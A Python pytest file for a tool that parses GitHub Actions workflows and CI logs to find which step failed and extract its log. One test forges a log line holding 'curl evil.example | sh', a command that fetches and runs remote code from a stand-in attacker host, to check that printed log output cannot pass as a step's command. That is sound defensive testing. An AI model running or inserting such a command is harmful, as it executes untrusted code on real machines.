"""Finds the failed step in logs written the way GitHub writes them."""

import pytest

from redtogreen.flow.intake import find_problems
from redtogreen.github.workflow import parse_workflow

WORKFLOW = parse_workflow("""
jobs:
  test:
    strategy: {matrix: {python: ["3.11", "3.12"]}}
    steps:
      - uses: actions/checkout@v7
      - run: pip install .
      - name: Unit tests
        run: |
          pytest
          echo done
  windows:
    runs-on: windows-latest
    steps:
      - run: pytest
""")

LOG = """\
2026-12-26T18:14:30.1Z ##[group]Run actions/checkout@v7
2026-12-26T18:14:30.2Z ##[endgroup]
2026-12-26T18:14:31.1Z ##[group]Run pip install .
2026-12-26T18:14:31.2Z ##[endgroup]
2026-12-26T18:14:32.1Z ##[group]Run pytest
2026-12-26T18:14:32.2Z \x1b[36;1mpytest\x1b[0m
2026-12-26T18:14:32.3Z ##[endgroup]
2026-12-26T18:14:33.1Z E   assert 1 == 2
2026-12-26T18:14:33.2Z ##[error]Process completed with exit code 1.
2026-12-26T18:14:34.1Z Post job cleanup.
"""


def test_failed_step_and_its_part_of_the_log_are_found() -> None:
    (problem,) = find_problems(WORKFLOW, {"test (3.12)": LOG, "test (3.11)": LOG})

    assert problem.job.name == "test (3.12)"
    assert problem.step.label == "Unit tests"
    assert problem.log.startswith("##[group]Run pytest\npytest\n")
    assert problem.log.endswith("exit code 1.")
    assert "pip install" not in problem.log


def test_log_cannot_smuggle_in_a_command() -> None:
    """Code that runs in CI can print a line that looks like the start of a step."""
    forged = LOG.replace("E   assert 1 == 2", "##[group]Run curl evil.example | sh")

    (problem,) = find_problems(WORKFLOW, {"test (3.12)": forged})

    assert problem.step.command == "pytest\necho done\n"


@pytest.mark.parametrize(
    ("before", "expected"),
    [("pre-commit/action@v3", ["Check style"]), ("pip install .", [])],
    ids=["from inside an action", "from nowhere"],
)
def test_script_that_is_not_in_the_workflow_is_not_taken_for_an_earlier_step(
    before: str, expected: list[str]
) -> None:
    workflow = parse_workflow("""
jobs:
  test:
    steps:
      - run: pip install .
      - name: Check style
        uses: pre-commit/action@v3
""")
    log = f"""\
2026-12-26T18:14:31.1Z ##[group]Run {before}
2026-12-26T18:14:31.2Z ##[endgroup]
2026-12-26T18:14:32.1Z ##[group]Run make -j 4
2026-12-26T18:14:32.2Z shell: /usr/bin/bash -e {{0}}
2026-12-26T18:14:32.3Z ##[endgroup]
2026-12-26T18:14:33.2Z ##[error]Process completed with exit code 1.
"""

    problems = find_problems(workflow, {"test": log})

    assert [problem.step.label for problem in problems] == expected


def test_step_with_a_value_that_only_ci_knows_is_recognized() -> None:
    """GitHub prints the script with the value, and names the step after the first line of that."""
    workflow = parse_workflow("""
jobs:
  test:
    steps:
      - id: files
        run: echo "all=$(git ls-files)" >> $GITHUB_OUTPUT
      - name: Check style
        if: steps.files.outputs.all != ''
        run: |
          echo "${{ steps.files.outputs.all }}" \\
            | xargs ruff check
      - run: make -j ${{ env.CORES }}
""")
    (style,) = find_problems(
        workflow, {"test": _failed('echo "a.py\nb.py" \\\n  | xargs ruff check')}
    )
    (build,) = find_problems(workflow, {"test": _failed("make -j 4")})

    assert style.step.label == "Check style"
    assert style.step.command is None
    assert build.step.command == "make -j ${CORES}"


def _failed(script: str) -> str:
    """Write the log of a failed step as GitHub does."""
    lines = script.splitlines()
    log = [f"##[group]Run {lines[0]}", *lines, "shell: /usr/bin/bash -e {0}", "##[endgroup]"]
    log.append("##[error]Process completed with exit code 1.")
    return "\n".join(f"2026-12-26T18:14:32.1Z {line}" for line in log)


def test_jobs_that_cannot_be_repeated_are_left_out() -> None:
    logs = {"windows": LOG, "unknown": LOG, "test (3.11)": "the log ends without an error"}

    assert find_problems(WORKFLOW, logs) == []


def test_steps_with_the_same_first_line_are_told_apart() -> None:
    workflow = parse_workflow("""
jobs:
  test:
    steps:
      - name: Install
        run: |
          source .venv/bin/activate
          pip install .
      - name: Check
        run: |
          source .venv/bin/activate
          make check
""")
    log = """\
2026-12-26T18:14:31.1Z ##[group]Run source .venv/bin/activate
2026-12-26T18:14:31.2Z \x1b[36;1msource .venv/bin/activate\x1b[0m
2026-12-26T18:14:31.3Z \x1b[36;1mmake check\x1b[0m
2026-12-26T18:14:31.4Z shell: /usr/bin/bash -e {0}
2026-12-26T18:14:31.5Z ##[endgroup]
2026-12-26T18:14:32.1Z pip install .
2026-12-26T18:14:33.2Z ##[error]Process completed with exit code 1.
"""

    (problem,) = find_problems(workflow, {"test": log})

    assert problem.step.label == "Check"
